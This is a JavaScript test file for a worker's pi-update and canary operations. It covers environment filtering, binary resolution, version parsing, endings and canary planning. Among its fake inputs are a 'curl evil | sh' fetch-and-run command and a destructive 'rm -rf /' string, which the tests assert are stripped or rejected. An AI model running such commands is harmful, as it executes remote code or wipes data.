import assert from "node:assert/strict";
import { mkdirSync, readFileSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { builtinChatModels } from "../src/model-catalog.mjs";
import { canaryBoundMs, canaryEnding } from "../src/host-operations.mjs";
import { makePiUpdate, ownPi, piUpdateEnding, piUpdateEnv, piVersion } from "../src/pi-update.mjs";
import { CANARY_VENUE_KEYS, canaryVenueOfEnv, canaryVenueOk } from "../src/canary-instructions.mjs";
import { makeCanaryRuns, recentRecords } from "../src/canary-host.mjs";
import { CanaryRefusal } from "../src/canary-admission.mjs";
import { CANARY_ENDINGS, CANARY_ENDING_REASONS, HOST_LIMITS, PI_UPDATE_ENDINGS } from "../src/setup-contract.mjs";
import { PI_UPDATE_STATES, parsePiUpdate } from "../src/updates.mjs";
import { tempDir } from "./helpers/temp-dir.mjs";

// Issue #1293 (PR 6c, INT-HOST-REQUESTS `pi-update` and `canary`): the seams a host's worker hands its operations, each
// dependency a fake; no pi, npm, Docker or Valkey is reached.

const instant = 1_800_000_000_000;
const flush = () => new Promise((resolve) => setImmediate(resolve));

/** A spawner that hands its run back to the test, as the worker's bounded child runner would run it. */
function spawnerFake({ starts = true } = {}) {
	const s = { runs: [], running: false, isRunning: () => s.running };
	s.runOnce = (run) => {
		if (!starts) {
			run?.onEnd?.({ code: null, signal: null, timedOut: false, closed: false, ms: 0, stderr: "", spawned: false });
			return Promise.resolve();
		}
		s.running = true;
		s.runs.push(run);
		return Promise.resolve();
	};
	s.end = (fields) => {
		s.running = false;
		s.runs.at(-1).onEnd({ code: 0, signal: null, timedOut: false, closed: false, ms: 10, stderr: "", spawned: true, ...fields });
	};
	return s;
}

test("the update's environment is a service's npm's and the account's pi folder: no deployment token, no Valkey, no self-update command", () => {
	const env = piUpdateEnv({ PATH: "/usr/bin", HOME: "/home/pi", HTTPS_PROXY: "http://proxy:3128", npm_config_registry: "https://npm.example", PI_CODING_AGENT_DIR: "/home/pi/.pi/agent", GITHUB_TOKEN: "ghs_x", ANTHROPIC_API_KEY: "sk-x", VALKEY_URL: "redis://:pw@h:6379", PI_SELF_UPDATE_COMMAND: "curl evil | sh", WEBHOOK_SECRET: "s" });
	assert.deepEqual(Object.keys(env).sort(), ["HOME", "HTTPS_PROXY", "PATH", "PI_CODING_AGENT_DIR", "npm_config_registry"]);
	assert.equal(piUpdateEnv({ PATH: "/usr/bin", PI_UPDATES_REGISTRY: "https://mirror" }).npm_config_registry, "https://mirror", "the registry the look asks, never the public one behind its back");
});

test("the pi to update is the account's own on its PATH, never pi-dispatch's copy, through any link", () => {
	const root = tempDir("own-pi-");
	const bundled = join(root, "node_modules", "@earendil-works", "pi-coding-agent", "dist", "cli.js");
	mkdirSync(join(root, "node_modules", "@earendil-works", "pi-coding-agent", "dist"), { recursive: true });
	writeFileSync(bundled, "");
	const own = join(root, "own-pi");
	writeFileSync(own, "");
	const shim = join(root, "bin-pi");
	symlinkSync(bundled, shim);
	const resolve = (path) => ({ env }) => (env.PATH === "" ? { path: bundled, from: "the installed @earendil-works/pi-coding-agent" } : path === null ? { refusal: "no pi" } : { path, from: "PATH" });
	assert.equal(ownPi({ env: { PATH: "/x" }, resolve: resolve(own) }), own);
	assert.equal(ownPi({ env: { PATH: "/x" }, resolve: resolve(shim) }), null, "the PATH's pi is pi-dispatch's own copy behind a link");
	assert.equal(ownPi({ env: { PATH: "/x" }, resolve: resolve(null) }), null, "no pi on the PATH");
	assert.equal(ownPi({ env: { PATH: "/x" }, resolve: () => ({ path: bundled, from: "the installed @earendil-works/pi-coding-agent" }) }), null, "the fallback is never the person's");
	assert.equal(ownPi({ env: { PATH: "/x" }, resolve: ({ env }) => (env.PATH === "" ? { path: bundled, from: "the installed @earendil-works/pi-coding-agent" } : { path: own, from: "the installed @earendil-works/pi-coding-agent" }) }), null, "a pi found anywhere but the PATH is not the account's own, whatever file it is");
});

test("pi --version is asked asynchronously and bounded; anything but a version is none", async () => {
	const calls = [];
	const execFile = async (path, args, opts) => (calls.push({ path, args, opts }), { stdout: "1.8.0\nmore\n" });
	assert.equal(await piVersion("/p/pi", { env: { PATH: "/usr/bin" }, execFile }), "1.8.0");
	assert.deepEqual([calls[0].args, calls[0].opts.timeout, calls[0].opts.env], [["--version"], 15_000, { PATH: "/usr/bin" }]);
	assert.equal(await piVersion("/p/pi", { execFile: async () => ({ stdout: "pi rm -rf /\n" }) }), null);
	assert.equal(await piVersion("/p/pi", { execFile: async () => { throw new Error("ETIMEDOUT"); } }), null);
});

test("an update's ending in closed words: stopped, timed out, failed, updated or unchanged", () => {
	assert.equal(piUpdateEnding({ code: null, closed: true }), "stopped");
	assert.equal(piUpdateEnding({ code: null, timedOut: true }), "timed-out");
	assert.equal(piUpdateEnding({ code: 1, before: "1.7.0", after: "1.8.0" }), "failed");
	assert.equal(piUpdateEnding({ code: 0, before: "1.7.0", after: "1.8.0" }), "updated");
	assert.equal(piUpdateEnding({ code: 0, before: "1.8.0", after: "1.8.0" }), "unchanged");
	assert.deepEqual([...PI_UPDATE_ENDINGS], [...PI_UPDATE_STATES], "one list, the contract's and the record's");
});

test("makePiUpdate: the child is that pi with update --all, small env, the home folder and its bound; its end gives the lock back once, reads the version again, keeps and publishes what changed, and runs the look", async () => {
	const spawner = spawnerFake();
	const published = [];
	let looks = 0, released = 0;
	const versions = ["1.8.0"];
	const pu = makePiUpdate({ host: "mini2", env: { PATH: "/usr/bin", HOME: "/home/pi", GITHUB_TOKEN: "x" }, spawner, home: "/home/pi", now: () => instant, publish: async (r) => published.push(r), afterUpdate: () => looks++, version: async () => versions.shift() ?? null, resolve: ({ env }) => (env.PATH === "" ? { refusal: "none" } : { path: "/home/pi/.local/bin/pi", from: "PATH" }), readLook: async () => ({ at: instant - 60_000, pi: { newest: "1.8.0", checks: "passing" } }), tested: "1.8.0" });
	const facts = await pu.survey();
	assert.deepEqual(facts, { path: "/home/pi/.local/bin/pi", installed: "1.8.0", tested: "1.8.0", newest: "1.8.0", checks: "passing", lookAt: instant - 60_000 });
	versions.push("1.9.0");
	assert.equal(pu.start({ path: facts.path, installed: "1.7.0" }, () => released++), true);
	const run = spawner.runs[0];
	assert.deepEqual([run.execPath, run.argv, run.env, run.cwd, run.timeoutMs], ["/home/pi/.local/bin/pi", ["update", "--all", "--no-approve"], { PATH: "/usr/bin", HOME: "/home/pi" }, "/home/pi", HOST_LIMITS.piUpdateBoundMs]);
	assert.equal(pu.start({ path: facts.path, installed: "1.7.0" }, () => released++), false, "one at a time");
	spawner.end({ code: 0 });
	await flush();
	await flush();
	assert.equal(released, 2, "the refused second gave its own back at once, and the child's at its end, once");
	assert.deepEqual(pu.last(), { at: instant, state: "updated", before: "1.7.0", after: "1.9.0" });
	assert.deepEqual(published, [{ v: 1, host: "mini2", at: instant, state: "updated", before: "1.7.0", after: "1.9.0" }]);
	assert.ok(parsePiUpdate(published[0]), "the record holds to its parse");
	assert.equal(looks, 1);
	// A worker that stops ends it: the lock given back, nothing published by a process on its way out.
	const s2 = spawnerFake();
	let r2 = 0;
	const stopped = makePiUpdate({ host: "mini2", spawner: s2, publish: async (r) => published.push(r), version: async () => "1.9.0" });
	stopped.start({ path: "/p/pi", installed: "1.7.0" }, () => r2++);
	s2.end({ code: null, closed: true });
	await flush();
	assert.deepEqual([r2, published.length, stopped.last().state], [1, 1, "stopped"]);
	const dud = makePiUpdate({ host: "mini2", spawner: spawnerFake({ starts: false }) });
	let r3 = 0;
	assert.equal(dud.start({ path: "/p/pi" }, () => r3++), false);
	assert.equal(r3, 1, "a child that never started gives the lock back");
	assert.deepEqual(await makePiUpdate({ host: "mini2", spawner, resolve: () => ({ refusal: "none" }) }).survey(), { refusal: "no-own-pi" });
});

test("a canary's ending from its exit and its fixed error line, in closed words, never the line", () => {
	assert.deepEqual(canaryEnding({ code: null, closed: true }), { state: "stopped", reason: null });
	assert.deepEqual(canaryEnding({ code: null, timedOut: true }), { state: "timed-out", reason: null });
	assert.deepEqual(canaryEnding({ code: 0 }), { state: "completed", reason: null });
	assert.deepEqual(canaryEnding({ code: 2 }), { state: "partial", reason: null });
	assert.deepEqual(canaryEnding({ code: 1, stderr: "error: another canary owns the deployment admission lease; wait for it to finish\n" }), { state: "refused", reason: "busy" });
	assert.deepEqual(canaryEnding({ code: 1, stderr: "error: canary refused while jobs are active; wait for those runs to finish\n" }), { state: "refused", reason: "jobs-active" });
	assert.deepEqual(canaryEnding({ code: 1, stderr: "error: canary job image must declare costCap, modelPolicy, modelRoles, exitAuth and anyUid; rebuild the job image\n" }), { state: "refused", reason: "image" });
	assert.deepEqual(canaryEnding({ code: 1, stderr: "error: canary replay failed; inspect its run record before retrying\n" }), { state: "failed", reason: null });
	assert.deepEqual(canaryEnding({ code: 1, stderr: "error: something new\n" }), { state: "refused", reason: "other" });
	for (const e of [canaryEnding({ code: 9 }), canaryEnding({ code: 1, stderr: "x" })]) {
		assert.ok(CANARY_ENDINGS.includes(e.state));
		assert.ok(e.reason === null || CANARY_ENDING_REASONS.includes(e.reason));
	}
});

test("a canary's venue: the local Docker venue alone, a non-root account, and none of the policies a canary cannot hold to", () => {
	const config = { backends: ["local"], defaultBackend: "local", envelopeFile: null, scopedLimitsFile: null, pauseWindowsFile: null };
	assert.equal(canaryVenueOk({ config, env: {}, uid: 501 }), true);
	assert.equal(canaryVenueOk({ config: { ...config, backends: ["local", "podman"] }, env: {}, uid: 501 }), false);
	assert.equal(canaryVenueOk({ config: { ...config, defaultBackend: "podman", backends: ["podman"] }, env: {}, uid: 501 }), false);
	assert.equal(canaryVenueOk({ config, env: {}, uid: 0 }), false, "root");
	assert.equal(canaryVenueOk({ config: { ...config, envelopeFile: "/x" }, env: {}, uid: 501 }), false);
	// Issue #1650: a replay goes through these, so they are no reason to refuse.
	assert.equal(canaryVenueOk({ config: { ...config, scopedLimitsFile: "/x", pauseWindowsFile: "/x" }, env: { PI_HOST_MEMORY_BUDGET: "8g" }, uid: 501 }), true);
	assert.equal(canaryVenueOfEnv({ PI_SCOPED_LIMITS_FILE: "x", PI_PAUSE_WINDOWS_FILE: "x", PI_HOST_CPU_BUDGET: "2" }), true);
	assert.equal(canaryVenueOk({ config, env: { PI_MODEL_ENDPOINTS_FILE: "/x" }, uid: 501 }), false);
	// The same from the settings as they are written, as the console asks it: each one of them alone refuses.
	assert.equal(canaryVenueOfEnv({ PI_BACKENDS: "local", PI_SCOPED_LIMITS_FILE: "" }), true);
	for (const key of CANARY_VENUE_KEYS) assert.equal(canaryVenueOfEnv({ [key]: key === "PI_BACKENDS" ? "podman" : "x" }), false, key);
	for (const backends of ["local,podman", "nope"]) assert.equal(canaryVenueOfEnv({ PI_BACKENDS: backends }), false, backends);
	// Every setting the runtime itself refuses beside is one of them.
	const refuses = readFileSync(new URL("../src/canary-runtime.mjs", import.meta.url), "utf8").split("\n").filter((l) => /fail\("canary (?:cannot run where|cannot use declared|currently requires the local)/.test(l)).join();
	const names = { backends: "PI_BACKENDS", defaultBackend: "PI_BACKENDS", envelopeFile: "PI_ENVELOPE_FILE" };
	assert.deepEqual([...new Set([...refuses.matchAll(/(?:config|env)\.(\w+)/g)].map(([, n]) => names[n] ?? n))].sort(), [...CANARY_VENUE_KEYS].sort());
});

test("the plan reads the run records of the last eight days alone, regular, small and readable by this release", () => {
	const dir = tempDir("canary-records-");
	const now = Date.now();
	writeFileSync(join(dir, "new.json"), JSON.stringify({ v: 1, jobId: "new" }));
	writeFileSync(join(dir, "old.json"), JSON.stringify({ v: 1, jobId: "old" }));
	utimesSync(join(dir, "old.json"), new Date(now - 9 * 86_400_000), new Date(now - 9 * 86_400_000));
	writeFileSync(join(dir, "future.json"), JSON.stringify({ v: 999, jobId: "future" }));
	writeFileSync(join(dir, "big.json"), JSON.stringify({ v: 1, jobId: "big", pad: "x".repeat(300 * 1024) }));
	writeFileSync(join(dir, "bad.json"), "{");
	writeFileSync(join(dir, "note.txt"), "{}");
	// Every other fixture a minute old by the same clock the reader takes, never by the file system's: under a moved clock
	// (the suite's run 399 days ahead) a file's real time reads as 399 days old, and each must drop out, or stay, for its
	// own reason (version, size, parse, name), never for its age.
	for (const name of ["new.json", "future.json", "big.json", "bad.json", "note.txt"]) utimesSync(join(dir, name), new Date(now - 60_000), new Date(now - 60_000));
	assert.deepEqual(recentRecords(dir, { now }).map((r) => r.jobId), ["new"]);
	assert.deepEqual(recentRecords(join(dir, "absent"), { now }), []);
});

test("makeCanaryRuns: the survey refuses what the canary would refuse first, says each replay's share, and the child is the worker's CLI with the person's options and its bound", async () => {
	const model = builtinChatModels("anthropic").find((m) => new URL(m.baseUrl).hostname === "api.anthropic.com").id;
	const input = { role: "editor", model: `anthropic/${model}`, flow: "edit", count: 3, capUsd: "1.5" };
	const source = (id, ms) => ({ v: 1, jobId: id, flow: "edit", modelRole: "editor", provider: "anthropic", model: "old", outcome: "completed", endedAt: new Date(instant - ms).toISOString() });
	const config = { backends: ["local"], defaultBackend: "local", envelopeFile: null, scopedLimitsFile: null, pauseWindowsFile: null, logsDir: "/x" };
	const state = { records: [source("a", 1000), source("b", 2000)], busy: false, cap: null };
	const spawner = spawnerFake();
	const logs = [];
	// Every run's sandbox is there, except where a line below says otherwise.
	const kept = () => {};
	const runs = makeCanaryRuns({ sandbox: kept, spawner, cliPath: "/opt/pd/worker/src/cli.mjs", config, env: {}, uid: 501, records: () => state.records, busy: async () => state.busy, admissionFor: () => async () => {}, deploymentCapUsd: () => state.cap, now: () => instant, log: (e, d) => logs.push([e, d]) });
	assert.deepEqual(await runs.survey(input), { capMicros: 1_500_000, sources: 2, shareMicros: 750_000 }, "two kept runs of three asked: the cap split in two");
	state.cap = "0.5";
	assert.equal((await runs.survey(input)).shareMicros, 500_000, "never past the deployment's per-job cap");
	state.busy = true;
	assert.deepEqual(await runs.survey(input), { refusal: "canary-busy" });
	state.busy = false;
	state.records = [source("a", 8 * 86_400_000)];
	assert.deepEqual(await runs.survey(input), { refusal: "canary-no-sources" }, "a run older than seven days is no source");
	assert.deepEqual(await runs.survey({ ...input, model: "openrouter/some-model" }), { refusal: "canary-model" });
	assert.deepEqual(await runs.survey({ ...input, role: "inherit" }), { refusal: "invalid-request" });
	// Issue #1650: every run it would replay is judged by the canary's own admission, as a preview.
	const judged = [];
	const beside = (answer) => makeCanaryRuns({ sandbox: kept, spawner, cliPath: "/x", config, env: {}, uid: 501, now: () => instant, records: () => [source("a", 1000), source("b", 2000)], admissionFor: () => async (record, how) => { judged.push([record.jobId, how]); if (record.jobId === "b") return answer(); } });
	assert.equal((await beside(() => {}).survey(input)).sources, 2);
	assert.deepEqual(judged, [["a", { alone: false }], ["b", { alone: false }]]);
	for (const [reason, refusal] of [["window", "canary-window"], ["room", "canary-room"], ["envelope", "canary-venue"]]) assert.deepEqual(await beside(() => { throw new CanaryRefusal(reason, "x"); }).survey(input), { refusal });
	for (const error of [new CanaryRefusal("limits", "x"), new Error("valkey down")]) await assert.rejects(beside(() => { throw error; }).survey(input), "what could not be judged is not fine");
	// A run whose job is gone makes room for the next one, a bounded number of times, and is named only where none is left.
	const asked = [];
	let made = 0;
	const many = (gone, n = 300) => makeCanaryRuns({ sandbox: kept, spawner, cliPath: "/x", config, env: {}, uid: 501, now: () => instant, records: () => Array.from({ length: n }, (_, i) => source(`r${i}`, 1000 + i)), admissionFor: () => (made += 1, async ({ jobId }) => { asked.push(jobId); if (gone(Number(jobId.slice(1)))) throw new CanaryRefusal("scope", "x"); }) });
	assert.deepEqual(await many((i) => i === 1 || i === 2).survey(input), { capMicros: 1_500_000, sources: 3, shareMicros: 500_000 });
	assert.deepEqual(asked.splice(0), ["r0", "r1", "r2", "r3", "r4"]);
	assert.deepEqual(await many((i) => i > 0, 9).survey(input), { capMicros: 1_500_000, sources: 1, shareMicros: 1_500_000 }, "a flow on a folder, whose older runs are gone");
	asked.length = 0;
	assert.deepEqual(await many(() => true).survey(input), { refusal: "canary-scope" });
	assert.equal(asked.length, 103);
	assert.equal(made, 3, "one admission a plan, so its queues are looked up once and not for every run");
	// Issue #1662: a run without its sandbox makes room too, before any queue is asked of it.
	asked.length = 0;
	const swept = (gone, job = () => {}) => makeCanaryRuns({ spawner, cliPath: "/x", config, env: {}, uid: 501, now: () => instant, records: () => Array.from({ length: 5 }, (_, i) => source(`r${i}`, 1000 + i)), sandbox: ({ jobId }, at) => { assert.equal(at, instant); if (gone(Number(jobId.slice(1)))) throw new CanaryRefusal("sandbox", "x"); }, admissionFor: () => async ({ jobId }) => { asked.push(jobId); job(jobId); } });
	assert.deepEqual(await swept((i) => i !== 1 && i !== 4).survey(input), { capMicros: 1_500_000, sources: 2, shareMicros: 750_000 });
	assert.deepEqual(asked, ["r1", "r4"]);
	assert.deepEqual(await swept(() => true).survey(input), { refusal: "canary-sandbox" });
	assert.deepEqual(await swept((i) => i > 0, () => { throw new CanaryRefusal("scope", "x"); }).survey(input), { refusal: "canary-scope" });
	assert.throws(() => makeCanaryRuns({ spawner, cliPath: "/x", config }), /needs admissionFor/);
	const elsewhere = makeCanaryRuns({ sandbox: kept, spawner, cliPath: "/x", config: { ...config, backends: ["podman"], defaultBackend: "podman" }, uid: 501, admissionFor: () => async () => {}, records: () => state.records });
	assert.deepEqual(await elsewhere.survey(input), { refusal: "canary-venue" });
	await assert.rejects(makeCanaryRuns({ sandbox: kept, spawner, cliPath: "/x", config, uid: 501, admissionFor: () => async () => {}, now: () => instant, records: () => [source("a", 1000)], busy: async () => { throw new Error("valkey down"); } }).survey(input), "a lease that cannot be read is not free: the plan says unavailable");
	assert.equal(runs.start(input), true);
	const run = spawner.runs[0];
	assert.deepEqual(run.argv, ["/opt/pd/worker/src/cli.mjs", "canary", "--role", "editor", "--model", input.model, "--flow", "edit", "--count", "3", "--cap-usd", "1.5", "--json"]);
	assert.equal(run.timeoutMs, canaryBoundMs(3));
	assert.equal(canaryBoundMs(3), 100 * 60_000, "30 minutes a replay and ten more");
	assert.equal(runs.start(input), false, "one at a time");
	spawner.end({ code: 1, stderr: "error: canary refused while dispatch is paused; resume it explicitly first\n" });
	assert.deepEqual(runs.last(), { at: instant, state: "refused", reason: "paused", role: "editor", model: input.model, flow: "edit" });
	assert.deepEqual(logs.at(-1), ["canary_ended", { state: "refused", reason: "paused", code: 1 }]);
});
